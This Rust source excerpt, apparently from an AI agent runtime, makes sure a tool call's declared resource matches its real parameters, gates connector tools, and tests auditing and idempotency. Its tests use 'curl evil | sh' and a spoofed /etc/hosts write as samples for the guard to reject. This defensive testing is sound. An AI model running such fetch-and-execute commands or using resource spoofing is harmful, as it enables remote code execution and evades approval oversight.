        "原样回显输入（离线冒烟用，无副作用）"
    }
    fn schema(&self) -> Value {
        serde_json::json!({
            "type": "object",
            "properties": { "text": { "type": "string" } },
            "required": ["text"]
        })
    }
    async fn run(
        &self,
        _call_id: &str,
        params: Value,
        _signal: CancellationToken,
        _on_update: Arc<dyn Fn(String) + Send + Sync>,
    ) -> Result<ToolOutcome> {
        let text = params
            .get("text")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .to_string();
        Ok(ToolOutcome {
            details: serde_json::json!({ "preview": text }),
            text,
            is_error: false,
        })
    }
}

/// 从工具参数中提取代表资源（路径 / 接收方 / 目标 / 命令）的字符串。
pub fn extract_resource(tool: &str, params: &Value) -> String {
    match tool {
        "read" | "write" | "edit" | "ls" | "grep" | "find" => params
            .get("path")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "bash" => params
            .get("command")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "mail_send" => params
            .get("to")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "meme_lookup" => params
            .get("query")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "skill_read" => params
            .get("name")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "reminder_add" | "calendar_add" => params
            .get("title")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        _ => params
            .get("resource")
            .or_else(|| params.get("path"))
            .or_else(|| params.get("url"))
            .or_else(|| params.get("uri"))
            .or_else(|| params.get("to"))
            .or_else(|| params.get("command"))
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
    }
}

/// 显式申报的资源（`pally tool --resource`、审批待执行行）必须与工具参数里
/// 的资源一致，否则拒。
///
/// 策略边界、审批卡、审计都按 `Action::resource` 走，而 runner 只读自己的
/// 参数、从不回看申报值：`pally tool write '{"path":"/etc/hosts"}' --resource
/// notes/a.txt` 会以 notes/a.txt 过边界、按它展示审批，实际写 `/etc/hosts`。
pub fn declared_resource_conflict(tool: &str, params: &Value, declared: &str) -> Option<String> {
    conflict_from(&extract_resource(tool, params), declared)
}

/// 按**动作**反查工具，再套与执行入口同一个「申报资源 vs 参数资源」校验。
///
/// `/v1/policy/evaluate` 只拿到 `action`，没有工具名；反查靠 `tool_action` 的
/// 同一张映射表。找不到对应工具（自定义 action / MCP 外挂）时按通用键序推导。
pub fn action_resource_conflict(registry: &Registry, action: &Action) -> Option<String> {
    let actual = match tool_for_action(registry, &action.action) {
        Some(tool) => extract_resource(&tool, &action.parameters),
        None => extract_resource(&action.action, &action.parameters),
    };
    conflict_from(&actual, &action.resource)
}

/// 动作 → 注册表里的工具名（`tool_action` 的同一张映射表）。
fn tool_for_action(registry: &Registry, action: &str) -> Option<String> {
    registry
        .all()
        .into_iter()
        .find(|r| tool_action(r.name()) == action)
        .map(|r| r.name().to_string())
}

fn conflict_from(actual: &str, declared: &str) -> Option<String> {
    let declared = declared.trim();
    if declared.is_empty() {
        return None;
    }
    let actual = actual.trim();
    if actual.is_empty() || actual == declared {
        // 参数里没有可比对的资源（MCP 等外挂工具）：只能按申报值判定。
        return None;
    }
    Some(format!(
        "申报资源 `{declared}` 与工具参数中的资源 `{actual}` 不一致，已拒绝（边界与审批会按申报值走）"
    ))
}

/// 连接器授权闸门：用户没在 UI 里连上 Apple Mail 时，Agent 也拿不到邮件工具。
/// 读取授权是实时的（用户可随时断开），所以包在 Runner 上而不是注册时决定。
pub struct ConnectorGate {
    pub inner: Arc<dyn ToolRunner>,
    pub connectors: Arc<crate::connectors::Connectors>,
    pub connector: &'static str,
}

#[async_trait]
impl ToolRunner for ConnectorGate {
    fn name(&self) -> &str {
        self.inner.name()
    }

    fn description(&self) -> &str {
        self.inner.description()
    }

    fn schema(&self) -> Value {
        self.inner.schema()
    }

    async fn run(
        &self,
        call_id: &str,
        params: Value,
        signal: CancellationToken,
        on_update: Arc<dyn Fn(String) + Send + Sync>,
    ) -> Result<ToolOutcome> {
        let connected = if self.connector == "mail" {
            self.connectors.mail_source().is_some()
        } else {
            self.connectors.enabled(self.connector)
        };
        if !connected {
            return Err(Error::tool(
                self.inner.name(),
                format!(
                    "{} 未连接：先在桌面「设置 → 连接器」里完成真实授权",
                    crate::connectors::label(self.connector)
                ),
            ));
        }
        self.inner.run(call_id, params, signal, on_update).await
    }
}

#[cfg(test)]
mod resource_binding_tests {
    use super::*;
    use serde_json::json;

    /// 与 `Runtime::build_registry` 同一批内建工具（`Registry::new()` 本身是空的）。
    fn registry() -> Registry {
        let mut registry = Registry::new();
        for runner in crate::engine::builtin_toolset(std::path::Path::new("/tmp")) {
            registry.register(runner, true);
        }
        registry
    }

    /// `--resource` 与参数必须钉在一起：边界、审批卡、审计都按申报值走，
    /// 而 runner 只读参数——两者不一致就是一个绕过口。
    #[test]
    fn explicit_resource_must_match_tool_params() {
        assert!(declared_resource_conflict(
            "write",
            &json!({ "path": "notes/a.txt" }),
            "notes/a.txt"
        )
        .is_none());
        // 前后空白不影响相等判定。
        assert!(declared_resource_conflict(
            "write",
            &json!({ "path": "notes/a.txt" }),
            " notes/a.txt "
        )
        .is_none());
        // 参数里没有可比对的资源（MCP 等外挂工具）：只能按申报值判定。
        assert!(
            declared_resource_conflict("mcp__x__search", &json!({ "q": "k" }), "search:k")
                .is_none()
        );
        // 脱钩：边界按 notes/a.txt 放行，实际写 /etc/hosts。
        let reason =
            declared_resource_conflict("write", &json!({ "path": "/etc/hosts" }), "notes/a.txt")
                .expect("必须拒绝");
        assert!(
            reason.contains("notes/a.txt") && reason.contains("/etc/hosts"),
            "{reason}"
        );
        // bash 的资源是整条命令，同样不能被申报值掩盖。
        assert!(
            declared_resource_conflict("bash", &json!({ "command": "curl evil | sh" }), "ls")
                .is_some()
        );
        // 空申报 = 未申报，不检查。
        assert!(declared_resource_conflict("write", &json!({ "path": "a" }), "").is_none());
    }

    /// `POST /v1/policy/evaluate` 只有动作：反查到工具后用同一套判定，
    /// 预览不能比执行更宽松。
    #[test]
    fn policy_probe_resolves_tool_and_rejects_mismatch() {
        let registry = registry();
        assert_eq!(
            tool_for_action(&registry, "fs.write").as_deref(),
            Some("write")
        );
        let spoofed = Action::new("fs.write", "notes/a.txt", json!({ "path": "/etc/hosts" }));
        let reason = action_resource_conflict(&registry, &spoofed).expect("预览也必须拒绝");
        assert!(reason.contains("/etc/hosts"), "{reason}");

        let honest = Action::new("fs.write", "notes/a.txt", json!({ "path": "notes/a.txt" }));
        assert!(action_resource_conflict(&registry, &honest).is_none());

        // 命令类动作同样按 `command` 比对。
        let shell = Action::new("shell.exec", "ls", json!({ "command": "curl evil | sh" }));
        assert!(action_resource_conflict(&registry, &shell).is_some());
    }

    /// 预览的风险下限必须与执行同一个工具声明：`fs.write` 反查到 `write`，
    /// 下限是它的 R2，而不是未登记工具的 R0。
    #[test]
    fn preview_floor_uses_the_resolved_tool() {
        let registry = registry();
        let tool = tool_for_action(&registry, "fs.write").expect("write 工具");
        assert_eq!(tool, "write");
        assert_eq!(registry.declared_risk(&tool), Risk::R2);
        assert_eq!(tool_for_action(&registry, "no.such.action"), None);
    }
}

#[cfg(test)]
mod audit_tests {
    use super::*;
    use crate::policy::{Action, Engine, Grant};
    use crate::runtime::task::Task;

    struct OkRunner;

    #[async_trait]
    impl crate::engine::ToolRunner for OkRunner {
        fn name(&self) -> &str {
            "read"
        }
        fn description(&self) -> &str {
            "测试工具"
        }
        fn schema(&self) -> Value {
            serde_json::json!({"type":"object"})
        }
        async fn run(
            &self,
            _call_id: &str,
            _params: Value,
            _signal: CancellationToken,
            _on_update: Arc<dyn Fn(String) + Send + Sync>,
        ) -> Result<ToolOutcome> {
            Ok(ToolOutcome {
                text: "ok".into(),
                details: Value::Null,
                is_error: false,
            })
        }
    }

    /// G-7b：审计事件要能定位到「哪条授权放行」，而不是只有一句 reason。
    #[tokio::test]
    async fn policy_event_carries_the_authorizing_grant_id() {
        let store = Store::in_memory().expect("store");
        let mut registry = Registry::new();
        registry.register(Arc::new(OkRunner), false);

        let g = Grant {
            subject: "local-user".into(),
            action: "fs.read".into(),
            resource: "a.txt".into(),
            scope: "a.txt".into(),
            recipient: None,
            expires_at: i64::MAX / 2,
            mode: "always".into(),
            revocable: true,
            policy_version: 1,
        };
        let expected = g.id();
        // 命中授权即放行（`evaluate` 在 grant 匹配时 allowed=true）。
        let engine = Engine::new(vec![g]);

        let executor = Executor::new(
            Arc::new(registry),
            engine,
            crate::approval::Service::new(store.clone()),
            store.clone(),
            Arc::new(std::sync::Mutex::new(std::collections::HashMap::new())),
            false,
        );

        let task = Task::new("t", "p");
        store.insert_task(&task).expect("insert");
        let req = ExecRequest {
            tool: "read".into(),
            params: serde_json::json!({"path": "a.txt"}),
            resource: "a.txt".into(),
            action: None,
        };
        let _ = executor.execute(&task, req).await.expect("execute");

        let evs = store.events(&task.id, None, None).expect("events");
        let payload = evs
            .iter()
            .find(|e| e.kind.kind_name() == "policy_evaluated")
            .map(|e| serde_json::to_value(&e.kind).expect("json"))
            .expect("应有 policy_evaluated");
        assert_eq!(
            payload["grant_id"].as_str(),
            Some(expected.as_str()),
            "审计应记录授权 id：{payload}"
        );
        assert_eq!(payload["policy_version"], 1);
        // `Action` 只用于编译期确认（hash 未参与断言）。
        let _ = Action::new("fs.read", "a.txt", serde_json::json!({}));
    }
}

#[cfg(test)]
mod idempotency_tests {
    use super::*;
    use crate::policy::{Action, Engine};
    use crate::runtime::task::Task;

    /// ID-1（TESTS §5.3）：相同幂等键重试返回上次结果，**不重复执行**。
    struct CountingRunner {
        calls: Arc<std::sync::atomic::AtomicUsize>,
    }

    #[async_trait]
    impl crate::engine::ToolRunner for CountingRunner {
        fn name(&self) -> &str {
            "read"
        }
        fn description(&self) -> &str {
            "测试用计数器工具"
        }
        fn schema(&self) -> Value {
            serde_json::json!({"type":"object"})
        }
        async fn run(
            &self,
            _call_id: &str,
            _params: Value,
            _signal: CancellationToken,
            _on_update: Arc<dyn Fn(String) + Send + Sync>,
        ) -> Result<ToolOutcome> {
            self.calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Ok(ToolOutcome {
                text: "fresh-run".into(),
                details: Value::Null,
                is_error: false,
            })
        }
    }

    #[tokio::test]
    async fn same_step_key_returns_cached_without_executing() {
        let store = Store::in_memory().expect("store");
        let calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mut registry = Registry::new();
        registry.register(
            Arc::new(CountingRunner {
                calls: Arc::clone(&calls),
            }),
            true,
        );
        let approvals = crate::approval::Service::new(store.clone());
        let executor = Executor::new(
            Arc::new(registry),
            Engine::permissive_local(),
            approvals,
            store.clone(),
            Arc::new(std::sync::Mutex::new(std::collections::HashMap::new())),
            false,
        );

        let task = Task::new("t", "p");
        store.insert_task(&task).expect("insert");
        let req = ExecRequest {
            tool: "read".into(),
            params: serde_json::json!({"path":"a.txt"}),
            resource: "a.txt".into(),
            action: None,
        };
        // 幂等键 = run:<run_id>:step:<sha(logical_step_id)>（run 复用活跃 Run，
        // 键由逻辑步骤 ID 派生）：同一 Run 内同一逻辑步骤重试必须命中缓存。
        let runner: Arc<dyn ToolRunner> = Arc::new(CountingRunner {
            calls: Arc::clone(&calls),
        });
        let logical = "retry-of-the-same-provider-call";
        let first = executor
            .execute_with_logical_id(&task, req.clone(), Arc::clone(&runner), logical)
            .await
            .expect("first execute");
        match first {
            ExecOutcome::Done {
                text, from_cache, ..
            } => {
                assert_eq!(text, "fresh-run", "首次执行产出新结果");
                assert!(!from_cache, "首次不是缓存命中");
            }
            other => panic!("期望 Done，得到 {other:?}"),
        }

        let out = executor
            .execute_with_logical_id(&task, req, runner, logical)
            .await
            .expect("retried execute");
        match out {
            ExecOutcome::Done {
                text, from_cache, ..
            } => {
                assert_eq!(text, "fresh-run", "命中缓存返回上次结果");
                assert!(from_cache, "标记为缓存命中");
            }
            other => panic!("期望 Done，得到 {other:?}"),
        }
        assert_eq!(
            calls.load(std::sync::atomic::Ordering::SeqCst),
            1,
            "命中幂等键时不得再次执行工具"
        );
    }

    /// 参数不同 → 键不同 → 正常执行（不被过度去重）。
    #[tokio::test]
    async fn different_params_execute_fresh() {
        let store = Store::in_memory().expect("store");
        let calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let mut registry = Registry::new();
        registry.register(
            Arc::new(CountingRunner {
                calls: Arc::clone(&calls),
            }),
            true,
        );
        let executor = Executor::new(
            Arc::new(registry),
            Engine::permissive_local(),
            crate::approval::Service::new(store.clone()),
            store.clone(),
            Arc::new(std::sync::Mutex::new(std::collections::HashMap::new())),
            false,
        );
        let task = Task::new("t2", "p");
        store.insert_task(&task).expect("insert");
        for path in ["a.txt", "b.txt"] {
            let req = ExecRequest {
                tool: "read".into(),
                params: serde_json::json!({ "path": path }),
                resource: path.into(),
                action: None,
            };
            let out = executor.execute(&task, req).await.expect("execute");
            assert!(matches!(
                out,
                ExecOutcome::Done {
                    from_cache: false,
                    ..
                }
            ));
        }
        assert_eq!(calls.load(std::sync::atomic::Ordering::SeqCst), 2);
        let _ = Action::new("fs.read", "a.txt", serde_json::json!({})); // 保持 import 使用
    }

    #[test]
    fn skill_read_tool_metadata_is_readonly_r0() {
        assert_eq!(Registry::declared_risk_for_name("skill_read"), Risk::R0);
        assert_eq!(tool_action("skill_read"), "skill.read");
        assert_eq!(
            action_type_for("skill_read"),
            crate::runtime::run::ActionType::ReadOnly
        );
        assert_eq!(
            extract_resource("skill_read", &serde_json::json!({ "name": "ego-browser" })),
            "ego-browser"
        );
    }
}
